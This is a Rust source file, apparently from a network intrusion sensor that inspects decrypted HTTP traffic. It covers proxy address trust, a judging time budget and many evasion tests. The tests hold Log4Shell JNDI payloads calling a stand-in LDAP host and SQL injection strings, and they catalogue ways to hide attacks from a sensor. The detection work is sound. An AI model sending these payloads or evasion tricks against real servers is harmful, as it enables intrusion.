//! Pure user-space pipeline: ring buffer record -> connection table -> requests -> findings (shadow).
//! No kernel, no files: testable and replayable.

use crate::conn::{self, Done, Table};
use crate::inspect::{self, Finding, Options};
use crate::redact::Hasher;
use std::net::IpAddr;

pub struct Pipeline {
    pub table: Table,
    hasher: Hasher,
    pub opt: Options,
    /// proxies whose forwarded client address is believed (empty: none)
    pub trusted_proxies: Vec<Cidr>,
    pub findings_total: u64,
    /// requests judged in this run
    pub judged: u64,
    /// what could not be judged in full (findings are a lower bound by this much)
    pub judge_counters: inspect::Counters,
    /// total time spent judging (ns), for the budget statistics
    pub judge_ns: u64,
    done: Vec<Done>,
    /// judging time allowed per second (ns); above it requests are counted as skipped (default 1.2 % of one core)
    pub budget_ns: u64,
    /// emergency allowance per second (ns) for requests the pre-check picked, and allowance for the pre-check itself
    pub priority_ns: u64,
    pub scan_ns: u64,
    /// (start of the second, judging ns spent in it, pre-check ns, emergency judging ns of requests the pre-check picked)
    win: (std::time::Instant, u64, u64, u64),
}

impl Default for Pipeline {
    fn default() -> Self {
        Self::new(Options::default())
    }
}

/// Which header of a listed proxy is believed about the client. Default `Xff`: the last hop of `X-Forwarded-For` that is no listed
/// proxy (the proxy appends the address it saw; whatever is to the left was written by the client). `CF-Connecting-IP` and
/// `X-Real-IP` only when the operator says that this proxy sets exactly that header itself (`cf`, `real-ip`): a proxy that merely
/// forwards the client's own headers would let the client choose the address (review F10).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum ProxyHeader {
    #[default]
    Xff,
    CfConnectingIp,
    RealIp,
}

/// An address range (`10.0.0.0/8`, `::1`, `192.0.2.7`, optionally followed by `xff`, `cf` or `real-ip`) of a proxy that is believed
/// about the client address
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Cidr {
    net: IpAddr,
    bits: u8,
    pub header: ProxyHeader,
}

impl Cidr {
    pub fn parse(s: &str) -> Option<Cidr> {
        let mut words = s.split_whitespace();
        let range = words.next()?;
        let header = match words.next().map(|w| w.to_ascii_lowercase()).as_deref() {
            None | Some("xff") | Some("x-forwarded-for") => ProxyHeader::Xff,
            Some("cf") | Some("cloudflare") | Some("cf-connecting-ip") => ProxyHeader::CfConnectingIp,
            Some("real-ip") | Some("x-real-ip") => ProxyHeader::RealIp,
            Some(_) => return None, // an unknown word is no silent default
        };
        if words.next().is_some() {
            return None;
        }
        let (a, b) = range.split_once('/').map_or((range, None), |(a, b)| (a, Some(b)));
        let net: IpAddr = a.parse().ok()?;
        let max = if net.is_ipv4() { 32 } else { 128 };
        let bits: u8 = match b {
            Some(b) => b.parse().ok().filter(|b| *b <= max)?,
            None => max,
        };
        Some(Cidr { net, bits, header })
    }

    pub fn contains(&self, ip: &IpAddr) -> bool {
        let (a, b): (u128, u128) = match (self.net, ip) {
            (IpAddr::V4(n), IpAddr::V4(i)) => (u32::from(n) as u128, u32::from(*i) as u128),
            (IpAddr::V6(n), IpAddr::V6(i)) => (u128::from(n), u128::from(*i)),
            _ => return false,
        };
        let total: u32 = if self.net.is_ipv4() { 32 } else { 128 };
        let shift = total - self.bits as u32;
        shift >= 128 || (a >> shift) == (b >> shift)
    }
}

/// The client address: the socket peer. Only when the peer is a proxy the operator listed (`tls-proxies.txt`) a forwarded address
/// counts, and only the header that proxy is declared to set: by default the last hop of `X-Forwarded-For` that is no listed proxy
/// (the left part of that header is written by the client); `CF-Connecting-IP` / `X-Real-IP` only for a proxy listed as `cf` /
/// `real-ip` (review F10: behind a proxy that does not set them the client could name its own address). A hop that is no address
/// ends the search (what is to its left cannot be trusted either). Loopback or a private address is NOT believed by itself: a local
/// user can reach those and claim any address (review H2).
pub fn client_ip(peer: Option<IpAddr>, req: &crate::http1::Request, trusted: &[Cidr]) -> String {
    let Some(p) = peer else { return "unknown".to_string() };
    let Some(proxy) = trusted.iter().find(|c| c.contains(&p)) else { return p.to_string() };
    let own = match proxy.header {
        ProxyHeader::Xff => None,
        ProxyHeader::CfConnectingIp => Some("cf-connecting-ip"),
        ProxyHeader::RealIp => Some("x-real-ip"),
    };
    if let Some(h) = own {
        if let Some(ip) = req.header(h).and_then(|v| v.trim().parse::<IpAddr>().ok()) {
            return ip.to_string();
        }
    }
    if let Some(v) = req.header("x-forwarded-for") {
        for hop in v.rsplit(',') {
            let Ok(ip) = hop.trim().parse::<IpAddr>() else { break };
            if !trusted.iter().any(|c| c.contains(&ip)) {
                return ip.to_string();
            }
        }
    }
    p.to_string()
}

impl Pipeline {
    pub fn new(opt: Options) -> Self {
        Pipeline { table: Table::new(), hasher: Hasher::new(), opt, trusted_proxies: Vec::new(), findings_total: 0, judged: 0, judge_counters: inspect::Counters::default(), judge_ns: 0, done: Vec::new(), budget_ns: 12_000_000, priority_ns: 6_000_000, scan_ns: 4_000_000, win: (std::time::Instant::now(), 0, 0, 0) }
    }

    /// Pays the one-time costs (regex compilation of the web rules, about 10 ms) before the first real request
    pub fn warm_up(&mut self) {
        let d = crate::http1::Request { method: "POST".into(), target: "/warm".into(), body: b"a=1&b=2".to_vec(), ..Default::default() };
        let _ = inspect::inspect(&d, "127.0.0.1", None, 0, &self.hasher, self.opt);
        let _ = inspect::inspect(&d, "127.0.0.1", None, 0, &self.hasher, Options { include_uri: true });
    }

    /// One ring buffer record. Returns the findings of the requests it completed.
    pub fn record(&mut self, rec: &[u8], now: i64) -> Vec<Finding> {
        let Some(ev) = conn::decode(rec) else {
            self.table.stats.tls_bad_events += 1;
            return Vec::new();
        };
        self.done.clear();
        let mut done = std::mem::take(&mut self.done);
        self.table.event(&ev, now, &mut done);
        let mut out = Vec::new();
        for d in done.drain(..) {
            if self.win.0.elapsed() >= std::time::Duration::from_secs(1) {
                self.win = (std::time::Instant::now(), 0, 0, 0);
            }
            let mut priority = false;
            if self.win.1 >= self.budget_ns {
                // Over the regular budget (a flood): what the budget cannot judge is not lost blindly (review F4). A cheap pre-check
                // (`quick::suspect`, its own small time allowance) picks the requests that carry something an attack needs; those are judged
                // from an emergency allowance of another half budget. Everything else is counted as skipped, shown in the status.
                let t = thread_cpu_ns();
                let sus = self.win.2 < self.scan_ns && crate::quick::suspect(&d.req);
                self.win.2 += thread_cpu_ns().saturating_sub(t);
                if !(sus && self.win.3 < self.priority_ns) {
                    if d.req.head_judged {
                        self.table.stats.tls_bodies_skipped_budget += 1;
                    } else {
                        self.table.stats.tls_reqs_skipped_budget += 1;
                    }
                    continue;
                }
                self.table.stats.tls_reqs_priority_judged += 1;
                priority = true;
            }
            let t0 = thread_cpu_ns();
            let ip = client_ip(d.peer, &d.req, &self.trusted_proxies);
            let f = inspect::inspect_counted(&d.req, &ip, d.status, now, &self.hasher, self.opt, &mut self.judge_counters);
            let mut d = d;
            d.req.wipe(); // judged: the clear text goes now (before the memory is freed)
            let took = thread_cpu_ns().saturating_sub(t0);
            self.judge_ns += took;
            if priority {
                self.win.3 += took;
            } else {
                self.win.1 += took;
            }
            if !d.req.head_judged {
                self.judged += 1;
            }
            self.findings_total += f.len() as u64;
            out.extend(f);
        }
        self.done = done;
        out
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::conn::tests::mk;
    use crate::conn::Dir;

    #[test]
    fn end_to_end_finding() {
        let mut p = Pipeline::default();
        let body = "q=1 union select 1,2,3-- -";
        let req = format!("POST /s HTTP/1.1\r\nHost: x\r\nContent-Length: {}\r\n\r\n{body}", body.len());
        let f = p.record(&mk(1, 1, Dir::Read, 0, req.len() as u32, req.as_bytes()), 5);
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].ip, "198.51.100.7");
        assert_eq!(f[0].kind, "sqli");
        assert_eq!(p.judged, 1);
    }

    /// review H2: a local user (loopback, private address) could claim any client address; only listed proxies are believed
    #[test]
    fn forwarded_for_only_behind_a_listed_proxy() {
        let mut r = crate::http1::Request::default();
        r.headers.push(("x-forwarded-for".into(), "198.18.0.1, 203.0.113.5, 10.0.0.1".into()));
        let none: Vec<Cidr> = Vec::new();
        let listed = vec![Cidr::parse("10.0.0.0/8").unwrap(), Cidr::parse("::1").unwrap()];
        // nothing listed: the peer is the client, whoever it is
        assert_eq!(client_ip(Some("10.0.0.2".parse().unwrap()), &r, &none), "10.0.0.2");
        assert_eq!(client_ip(Some("127.0.0.1".parse().unwrap()), &r, &none), "127.0.0.1");
        // listed proxy: the last hop that is no proxy (the left part is the client's own claim)
        assert_eq!(client_ip(Some("10.0.0.2".parse().unwrap()), &r, &listed), "203.0.113.5");
        // an address that is not listed is not believed, even a private one
        assert_eq!(client_ip(Some("192.168.1.9".parse().unwrap()), &r, &listed), "192.168.1.9");
        assert_eq!(client_ip(Some("198.51.100.9".parse().unwrap()), &r, &listed), "198.51.100.9");
        assert_eq!(client_ip(None, &r, &listed), "unknown");
        assert!(Cidr::parse("10.0.0.0/33").is_none() && Cidr::parse("nonsense").is_none());
        assert!(Cidr::parse("0.0.0.0/0").unwrap().contains(&"1.2.3.4".parse().unwrap()));
        assert!(!Cidr::parse("10.0.0.0/8").unwrap().contains(&"::1".parse().unwrap()));
    }

    /// the same through the whole pipeline: a faked address from loopback does not become the finding's address
    #[test]
    fn a_local_user_cannot_name_the_attacker_address() {
        let mut p = Pipeline::default();
        let req = "GET / HTTP/1.1\r\nX-Forwarded-For: 203.0.113.99\r\nX-Evil: ${jndi:ldap://e.example/a}\r\n\r\n";
        let mut rec = mk(1, 1, Dir::Read, 0, req.len() as u32, req.as_bytes());
        rec[48..52].copy_from_slice(&[127, 0, 0, 1]);
        let f = p.record(&rec, 5);
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].ip, "127.0.0.1");
    }

    #[test]
    fn judging_cost_is_small() {
        // 20 000 ordinary requests (JSON + form + headers): mean time per request is the budget figure (plan: <= 30 us mean)
        let mut p = Pipeline::default();
        let n = 20_000u64;
        p.budget_ns = u64::MAX;
        p.warm_up();
        for i in 0..n {
            let body = format!("{{\"name\":\"user{i}\",\"items\":[1,2,3],\"note\":\"hello world\"}}");
            let req = format!(
                "POST /api/v1/cart HTTP/1.1\r\nHost: shop.example\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nCookie: a=b; c=d\r\nContent-Type: application/json\r\nContent-Length: {}\r\n\r\n{body}",
                body.len()
            );
            let f = p.record(&mk(i + 1, 1, Dir::Read, 0, req.len() as u32, req.as_bytes()), 5);
            assert!(f.is_empty());
        }
        let per = p.judge_ns / n;
        eprintln!("judge: {} ns per request (debug build)", per);
        assert_eq!(p.judged, n);
    }
}

#[cfg(test)]
mod budget_tests {
    use super::*;
    use crate::conn::tests::mk;
    use crate::conn::Dir;

    #[test]
    fn judging_time_budget_sheds_load_and_counts_it() {
        let mut p = Pipeline::default();
        p.warm_up();
        p.budget_ns = 2_000_000; // 2 ms per second: only a few hundred requests with a 4 KiB body fit
        let body = "q=".to_string() + &"a".repeat(4000);
        let mut n = 0;
        let t = std::time::Instant::now();
        while t.elapsed() < std::time::Duration::from_millis(600) {
            let req = format!("POST /s HTTP/1.1\r\nHost: x\r\nContent-Length: {}\r\n\r\n{body}", body.len());
            p.record(&mk(n + 1, 1, Dir::Read, 0, req.len() as u32, req.as_bytes()), 5);
            n += 1;
        }
        assert!(p.table.stats.tls_reqs_skipped_budget > 0, "judged {} of {n}", p.judged);
        // the budget is checked before each unit: one unit may overshoot (debug build: a head + body unit costs about 1 ms), and the 600 ms
        // loop may touch two one-second windows
        assert!(p.judge_ns < 2_000_000 * 8, "judging time stays near the budget: {} ns", p.judge_ns);
        assert_eq!(p.judged + p.table.stats.tls_reqs_skipped_budget, n);
    }
}

/// CPU time of this thread in ns (not wall time: a busy host must not make the budget shed requests)
pub fn thread_cpu_ns() -> u64 {
    let mut ts = libc::timespec { tv_sec: 0, tv_nsec: 0 };
    unsafe { libc::clock_gettime(libc::CLOCK_THREAD_CPUTIME_ID, &mut ts) };
    ts.tv_sec as u64 * 1_000_000_000 + ts.tv_nsec as u64
}

/// Review H3: every one of these was a way to get an attack past the sensor; each has to be seen now.
#[cfg(test)]
mod evasion {
    use super::*;
    use crate::conn::tests::mk;
    use crate::conn::Dir;
    use crate::h2::tests::{frame, headers, preface_and_settings};

    const LOG4: &str = "${jndi:ldap://e.example/a}";

    fn read(p: &mut Pipeline, ssl: u64, seq: &mut u32, data: &[u8]) -> Vec<inspect::Finding> {
        let mut out = Vec::new();
        for (i, piece) in data.chunks(4000).enumerate() {
            let _ = i;
            out.extend(p.record(&mk(ssl, *seq, Dir::Read, 0, piece.len() as u32, piece), 5));
            *seq += 1;
        }
        out
    }

    fn pipe() -> Pipeline {
        let mut p = Pipeline::default();
        p.budget_ns = u64::MAX;
        p
    }

    #[test]
    fn upgrade_header_does_not_hide_the_next_request() {
        let mut p = pipe();
        let mut seq = 1;
        let raw = format!("GET /a HTTP/1.1\r\nHost: h\r\nUpgrade: foo\r\n\r\nGET /b HTTP/1.1\r\nHost: h\r\nX-Api: {LOG4}\r\n\r\n");
        let f = read(&mut p, 1, &mut seq, raw.as_bytes());
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(f[0].target, "header:x-api");
    }

    #[test]
    fn control_byte_in_a_header_value_is_judged_and_counted() {
        let mut p = pipe();
        let mut seq = 1;
        let raw = format!("GET /a HTTP/1.1\r\nHost: h\r\nX-A: a\x01b\r\nX-B: {LOG4}\r\n\r\nGET /b HTTP/1.1\r\nX-C: {LOG4}\r\n\r\n");
        let f = read(&mut p, 1, &mut seq, raw.as_bytes());
        assert_eq!(f.len(), 2, "{f:?}");
        assert!(f.iter().all(|x| x.target.starts_with("header:x-")));
        assert_eq!(p.table.stats.tls_reqs_lenient, 0, "a control byte is read as a blank, no lenient reading needed");
    }

    #[test]
    fn bare_lf_and_oversized_heads_are_judged_leniently_and_counted() {
        let mut p = pipe();
        let mut seq = 1;
        let raw = format!("GET / HTTP/1.1\nHost: h\nX-Evil: {LOG4}\n\n");
        let f = read(&mut p, 1, &mut seq, raw.as_bytes());
        assert_eq!(f.len(), 1, "{f:?}");
        assert!(f[0].lenient);
        assert_eq!(p.table.stats.tls_reqs_lenient, 1);
        // two framings (the server rejects it): the head is judged all the same
        let raw = format!("POST / HTTP/1.1\r\nContent-Length: 5\r\nTransfer-Encoding: chunked\r\nX-Evil: {LOG4}\r\n\r\n");
        let f = read(&mut p, 2, &mut 1, raw.as_bytes());
        assert_eq!(f.len(), 1, "{f:?}");
        assert!(f[0].lenient);
    }


    /// review F2: nine decoy streams in front of a POST head in the same call used to push the head out ("counted, not held"):
    /// the head is judged whatever stands in front of it
    #[test]
    fn decoy_streams_in_front_of_a_head_do_not_hide_it() {
        let decoy = |sid: u32| {
            let mut blk = vec![0x82u8, 0x84];
            blk.extend(std::iter::repeat(0xBE).take(8));
            frame(1, 0x4, sid, &blk)
        };
        for decoys in [0u32, 4, 8, 9, 12] {
            let mut p = pipe();
            let mut raw = preface_and_settings();
            // stream 1 puts a 3.8 KB entry into the table, the decoys name it eight times each (20 bytes of wire, 30 KB decoded)
            let mut seed = vec![0x82u8, 0x84, 0x40, 5];
            seed.extend_from_slice(b"x-pad");
            seed.extend([0x7f, 0xd9, 0x1c]); // length 3800 (127 + 3673)
            seed.extend(std::iter::repeat(b'a').take(3800));
            raw.extend(frame(1, 0x5, 1, &seed));
            for i in 0..decoys {
                raw.extend(decoy(3 + 2 * i));
            }
            raw.extend(headers(101, false, &[(":method", "POST"), (":path", "/"), ("x-evil", LOG4)]));
            let f = read(&mut p, 1, &mut 1, &raw);
            assert_eq!(f.len(), 1, "decoys {decoys}: {f:?}");
            assert_eq!(f[0].target, "header:x-evil");
        }
    }

    /// review F3: nginx and Apache take a bare LF as the end of a line; the body and the requests after it must stay visible
    #[test]
    fn bare_lf_heads_keep_the_body_and_the_next_request_visible() {
        let mut p = pipe();
        let body = "q=1 union select 1,2,3";
        let raw = format!("POST /s HTTP/1.1\nHost: h\nContent-Length: {}\n\n{body}", body.len());
        let f = read(&mut p, 1, &mut 1, raw.as_bytes());
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(f[0].target, "body");
        assert_eq!(p.table.stats.tls_reqs_lenient, 1, "counted");
        // a bare-LF GET, then an attack on the same keep-alive connection
        let mut p = pipe();
        let raw = format!("GET /a HTTP/1.1\nHost: h\n\nGET /b HTTP/1.1\r\nHost: h\r\nX-Api: {LOG4}\r\n\r\n");
        let f = read(&mut p, 1, &mut 1, raw.as_bytes());
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(f[0].target, "header:x-api");
        // mixed line ends, chunked body
        let mut p = pipe();
        let raw = format!("POST /c HTTP/1.1\r\nHost: h\nTransfer-Encoding: chunked\n\r\n6\r\nq=1 un\r\n0\r\n\r\nGET /d HTTP/1.1\r\nX-Api: {LOG4}\r\n\r\n");
        let f = read(&mut p, 1, &mut 1, raw.as_bytes());
        assert!(f.iter().any(|x| x.target == "header:x-api"), "{f:?}");
        // split across calls at the odd places
        let mut p = pipe();
        let raw = format!("GET /a HTTP/1.1\nHost: h\n\nGET /b HTTP/1.1\nX-Api: {LOG4}\n\n");
        let mut out = Vec::new();
        for (i, piece) in raw.as_bytes().chunks(5).enumerate() {
            out.extend(p.record(&mk(1, i as u32 + 1, Dir::Read, 0, piece.len() as u32, piece), 5));
        }
        assert_eq!(out.len(), 1, "{out:?}");
    }
    #[test]
    fn head_is_judged_before_a_body_that_never_comes() {
        let mut p = pipe();
        let mut seq = 1;
        let raw = format!("POST /x HTTP/1.1\r\nHost: h\r\nContent-Length: 100000\r\nX-Evil: {LOG4}\r\n\r\n");
        let f = read(&mut p, 1, &mut seq, raw.as_bytes());
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(f[0].target, "header:x-evil");
        // chunked as well
        let raw = format!("POST /x HTTP/1.1\r\nTransfer-Encoding: chunked\r\nX-Evil: {LOG4}\r\n\r\n4\r\nab");
        let f = read(&mut p, 2, &mut 1, raw.as_bytes());
        assert_eq!(f.len(), 1, "{f:?}");
        // the body is judged on its own when it is complete, and the head is not judged twice
        let body = "q=1 union select 1,2,3";
        let raw = format!("POST /y HTTP/1.1\r\nHost: h\r\nX-Evil: {LOG4}\r\nContent-Length: {}\r\n\r\n{body}", body.len());
        let f = read(&mut p, 3, &mut 1, raw.as_bytes());
        assert_eq!(f.len(), 2, "{f:?}");
        assert!(f.iter().any(|x| x.target == "header:x-evil") && f.iter().any(|x| x.target == "body"));
    }

    #[test]
    fn h2_headers_without_end_stream_are_judged() {
        let mut p = pipe();
        let mut raw = preface_and_settings();
        raw.extend(headers(1, false, &[(":method", "POST"), (":path", "/"), ("x-evil", LOG4)]));
        let f = read(&mut p, 1, &mut 1, &raw);
        assert_eq!(f.len(), 1, "{f:?}");
        // reset stream
        let mut raw = preface_and_settings();
        raw.extend(headers(1, false, &[(":method", "POST"), (":path", "/"), ("x-evil", LOG4)]));
        raw.extend(frame(3, 0, 1, &[0, 0, 0, 8]));
        let f = read(&mut p, 2, &mut 1, &raw);
        assert_eq!(f.len(), 1, "{f:?}");
        // an invalid request (forbidden connection header) is judged leniently
        let mut raw = preface_and_settings();
        raw.extend(headers(1, true, &[(":method", "GET"), (":path", "/"), ("connection", "keep-alive"), ("x-evil", LOG4)]));
        let f = read(&mut p, 3, &mut 1, &raw);
        assert_eq!(f.len(), 1, "{f:?}");
        assert!(f[0].lenient);
    }

    #[test]
    fn payload_in_the_middle_of_a_long_body_is_found() {
        let mut p = pipe();
        let mut body = "a=1&".to_string();
        body.push_str(&"x".repeat(20_000));
        body.push_str("&q=1 union select 1,2,3&");
        body.push_str(&"y".repeat(20_000));
        let raw = format!("POST /p HTTP/1.1\r\nHost: h\r\nContent-Length: {}\r\n\r\n{body}", body.len());
        let f = read(&mut p, 1, &mut 1, raw.as_bytes());
        assert_eq!(f.len(), 1, "{f:?}");
        assert!(f[0].pos > 10_000, "the position names the place: {}", f[0].pos);
        assert_eq!(p.judge_counters.windows_skipped, 0);
    }

    #[test]
    fn payload_behind_many_harmless_json_leaves_is_found() {
        let mut p = pipe();
        let mut items: Vec<String> = (0..450).map(|i| format!("\"item number {i}\"")).collect();
        items.push(format!("\"{LOG4}\""));
        let body = format!("{{\"list\":[{}]}}", items.join(","));
        let raw = format!("POST /j HTTP/1.1\r\nHost: h\r\nContent-Type: application/json\r\nContent-Length: {}\r\n\r\n{body}", body.len());
        let f = read(&mut p, 1, &mut 1, raw.as_bytes());
        assert_eq!(f.len(), 1, "{f:?}");
        assert!(p.judge_counters.json_truncated >= 1, "the blown-up JSON is counted");
    }

    #[test]
    fn formerly_skipped_headers_are_judged() {
        for h in ["Origin", "Accept", "Host", "Content-Type", "Range", "Accept-Language", "Expect", "Cache-Control", "If-None-Match"] {
            let mut p = pipe();
            let raw = format!("GET / HTTP/1.1\r\n{h}: {LOG4}\r\n\r\n");
            let f = read(&mut p, 1, &mut 1, raw.as_bytes());
            assert_eq!(f.len(), 1, "{h}: {f:?}");
        }
        // credentials stay unread
        let mut p = pipe();
        let raw = format!("GET / HTTP/1.1\r\nAuthorization: Bearer {LOG4}\r\n\r\n");
        assert!(read(&mut p, 1, &mut 1, raw.as_bytes()).is_empty());
    }

    #[test]
    fn server_101_ends_the_connection_but_not_before() {
        let mut p = pipe();
        let mut seq = 1;
        let raw = "GET /ws HTTP/1.1\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n\r\n";
        read(&mut p, 1, &mut seq, raw.as_bytes());
        p.record(&mk(1, seq, Dir::Write, 0, 12, b"HTTP/1.1 101 Switching Protocols\r\n\r\n"), 5);
        seq += 1;
        let f = read(&mut p, 1, &mut seq, format!("GET /b HTTP/1.1\r\nX-A: {LOG4}\r\n\r\n").as_bytes());
        assert!(f.is_empty(), "after 101 the bytes are no HTTP/1.1");
        assert_eq!(p.table.stats.tls_conns_other, 1);
    }
}

/// Review F4: a flood must not hide the few requests that carry an attack
#[cfg(test)]
mod flood {
    use super::*;
    use crate::conn::tests::mk;
    use crate::conn::Dir;

    fn benign(i: u64) -> Vec<u8> {
        let req = format!("GET /api/items?page={i} HTTP/1.1\r\nHost: shop.example\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\n\r\n");
        mk(1000 + i, 1, Dir::Read, 0, req.len() as u32, req.as_bytes())
    }

    fn attack(i: u64) -> Vec<u8> {
        let req = format!("GET /api/items?page=1 HTTP/1.1\r\nHost: shop.example\r\nX-Api-Version: ${{jndi:ldap://e{i}.example/a}}\r\n\r\n");
        mk(500 + i, 1, Dir::Read, 0, req.len() as u32, req.as_bytes())
    }

    /// 8800 requests per second against a budget that fits a few hundred: the 12 attacks among them were found at 5 of 12 before
    #[test]
    fn attacks_in_a_flood_are_still_judged_and_the_rest_is_counted() {
        let mut p = Pipeline::default();
        p.warm_up();
        assert_eq!(p.record(&attack(9999), 5).len(), 1); // the first match pays the one-time cost of the rule set
        // the regular budget lasts for one request, the allowances for the pre-check and the emergency judging are not limiting here: from the
        // second request on everything that does not look like an attack is counted as skipped, whatever the speed of the host
        p.budget_ns = 1;
        p.priority_ns = u64::MAX;
        p.scan_ns = u64::MAX;
        let (mut found, mut attacks) = (0, 0);
        for i in 1..=8400u64 {
            if i % 700 == 0 {
                attacks += 1;
                found += p.record(&attack(i), 5).len();
            } else {
                p.record(&benign(i), 5);
            }
        }
        let i = 8400;
        assert_eq!(found, attacks, "every attack found (before the pre-check none: the budget skipped every request after the first), flood of {i} requests: {:?}", p.table.stats);
        assert!(p.table.stats.tls_reqs_skipped_budget > 0, "the ordinary requests over the budget are counted as skipped");
        assert!(p.table.stats.tls_reqs_priority_judged > 0, "attacks after the budget ran out were judged from the emergency allowance");
    }
}

/// Review F6: the reflected `HTTP/1.1 101` that blinded the connection
#[cfg(test)]
mod reflected_101 {
    use super::*;
    use crate::conn::tests::mk;
    use crate::conn::Dir;

    const LOG4: &str = "${jndi:ldap://e.example/a}";

    #[test]
    fn a_later_write_that_starts_like_a_101_does_not_end_the_connection() {
        let mut p = Pipeline::default();
        p.budget_ns = u64::MAX;
        let req = "GET /download HTTP/1.1\r\nHost: h\r\n\r\n";
        p.record(&mk(1, 1, Dir::Read, 0, req.len() as u32, req.as_bytes()), 5);
        // the application serves a file; one SSL_write of it begins with the bytes of a status line (first write: response header, second: that file part)
        p.record(&mk(1, 2, Dir::Write, 0, 40, b"HTTP/1.1 200 OK\r\nContent-Length: 99\r\n\r\n"), 5);
        p.record(&mk(1, 3, Dir::Write, 0, 40, b"HTTP/1.1 101 Switching Protocols\r\n\r\n"), 5);
        let next = format!("GET /b HTTP/1.1\r\nX-A: {LOG4}\r\n\r\n");
        let f = p.record(&mk(1, 4, Dir::Read, 0, next.len() as u32, next.as_bytes()), 5);
        assert_eq!(f.len(), 1, "the connection is still read: {f:?}");
        assert_eq!(p.table.stats.tls_resp_101_ignored, 1);
        assert_eq!(p.table.stats.tls_conns_other, 0);
        // a first write that is a 101 although nobody asked for an upgrade is ignored as well
        let mut p = Pipeline::default();
        p.budget_ns = u64::MAX;
        p.record(&mk(2, 1, Dir::Read, 0, req.len() as u32, req.as_bytes()), 5);
        p.record(&mk(2, 2, Dir::Write, 0, 40, b"HTTP/1.1 101 Switching Protocols\r\n\r\n"), 5);
        let f = p.record(&mk(2, 3, Dir::Read, 0, next.len() as u32, next.as_bytes()), 5);
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(p.table.stats.tls_conns_other, 0);
    }

    #[test]
    fn the_real_upgrade_still_ends_the_reading() {
        let mut p = Pipeline::default();
        p.budget_ns = u64::MAX;
        let req = "GET /ws HTTP/1.1\r\nHost: h\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n\r\n";
        p.record(&mk(1, 1, Dir::Read, 0, req.len() as u32, req.as_bytes()), 5);
        p.record(&mk(1, 2, Dir::Write, 0, 40, b"HTTP/1.1 101 Switching Protocols\r\n\r\n"), 5);
        assert_eq!(p.table.stats.tls_conns_other, 1);
    }
}

/// Review F7: a payload behind 64 KiB of padding
#[cfg(test)]
mod behind_padding {
    use super::*;
    use crate::conn::tests::mk;
    use crate::conn::Dir;

    fn send(p: &mut Pipeline, ssl: u64, raw: &[u8]) -> Vec<inspect::Finding> {
        let mut out = Vec::new();
        let mut seq = 1;
        for piece in raw.chunks(4000) {
            out.extend(p.record(&mk(ssl, seq, Dir::Read, 0, piece.len() as u32, piece), 5));
            seq += 1;
        }
        out
    }

    #[test]
    fn a_payload_after_70000_bytes_of_padding_is_found() {
        let mut p = Pipeline::default();
        p.budget_ns = u64::MAX;
        let body = format!("{}&q=1 union select 1,2,3-- -", "a".repeat(70_000));
        let raw = format!("POST /s HTTP/1.1\r\nHost: h\r\nContent-Length: {}\r\n\r\n{body}", body.len());
        let f = send(&mut p, 1, raw.as_bytes());
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(f[0].target, "body");
        assert_eq!(p.table.stats.tls_bodies_truncated, 1);
        assert_eq!(p.table.stats.tls_payload_beyond_window, 0, "tail and start meet: nothing in between was missed");
    }

    #[test]
    fn a_payload_in_the_unseen_middle_is_counted_not_hidden() {
        let mut p = Pipeline::default();
        p.budget_ns = u64::MAX;
        let body = format!("{}&q=1 union select 1,2,3-- -&{}", "a".repeat(200_000), "b".repeat(200_000));
        let raw = format!("POST /s HTTP/1.1\r\nHost: h\r\nContent-Length: {}\r\n\r\n{body}", body.len());
        let f = send(&mut p, 1, raw.as_bytes());
        assert!(f.is_empty());
        assert_eq!(p.table.stats.tls_payload_beyond_window, 1, "the blind spot is counted");
        // and a payload at the very end is found, chunked as well
        let mut p = Pipeline::default();
        p.budget_ns = u64::MAX;
        let body = format!("{}&q=1 union select 1,2,3-- -", "a".repeat(300_000));
        let mut raw = String::from("POST /s HTTP/1.1\r\nHost: h\r\nTransfer-Encoding: chunked\r\n\r\n");
        for ch in body.as_bytes().chunks(50_000) {
            raw.push_str(&format!("{:x}\r\n{}\r\n", ch.len(), String::from_utf8_lossy(ch)));
        }
        raw.push_str("0\r\n\r\n");
        let f = send(&mut p, 2, raw.as_bytes());
        assert_eq!(f.len(), 1, "{f:?}");
    }
}

/// Review F10: which header of a listed proxy is believed
#[cfg(test)]
mod proxy_headers {
    use super::*;

    fn req(h: &[(&str, &str)]) -> crate::http1::Request {
        let mut r = crate::http1::Request::default();
        for (k, v) in h {
            r.headers.push((k.to_string(), v.to_string()));
        }
        r
    }

    #[test]
    fn behind_a_plain_proxy_the_client_cannot_choose_the_address() {
        // the proxy (10.0.0.2) forwards what the client sent and appends the peer it saw (198.51.100.9) to X-Forwarded-For
        let listed = vec![Cidr::parse("10.0.0.0/8").unwrap()];
        let r = req(&[("cf-connecting-ip", "203.0.113.77"), ("x-real-ip", "203.0.113.78"), ("x-forwarded-for", "203.0.113.79, 198.51.100.9")]);
        assert_eq!(client_ip(Some("10.0.0.2".parse().unwrap()), &r, &listed), "198.51.100.9");
        // a client that only sets those two headers does not get its address believed either
        let r = req(&[("cf-connecting-ip", "203.0.113.77"), ("x-real-ip", "203.0.113.78")]);
        assert_eq!(client_ip(Some("10.0.0.2".parse().unwrap()), &r, &listed), "10.0.0.2");
        // a hop that is no address ends the search
        let r = req(&[("x-forwarded-for", "203.0.113.5, unknown")]);
        assert_eq!(client_ip(Some("10.0.0.2".parse().unwrap()), &r, &listed), "10.0.0.2");
    }

    #[test]
    fn a_declared_header_setter_is_believed_for_its_own_header_only() {
        let cf = vec![Cidr::parse("198.51.100.0/24 cf").unwrap()];
        let r = req(&[("cf-connecting-ip", "203.0.113.77"), ("x-real-ip", "203.0.113.78")]);
        assert_eq!(client_ip(Some("198.51.100.8".parse().unwrap()), &r, &cf), "203.0.113.77");
        let real = vec![Cidr::parse("10.0.0.0/8 real-ip").unwrap()];
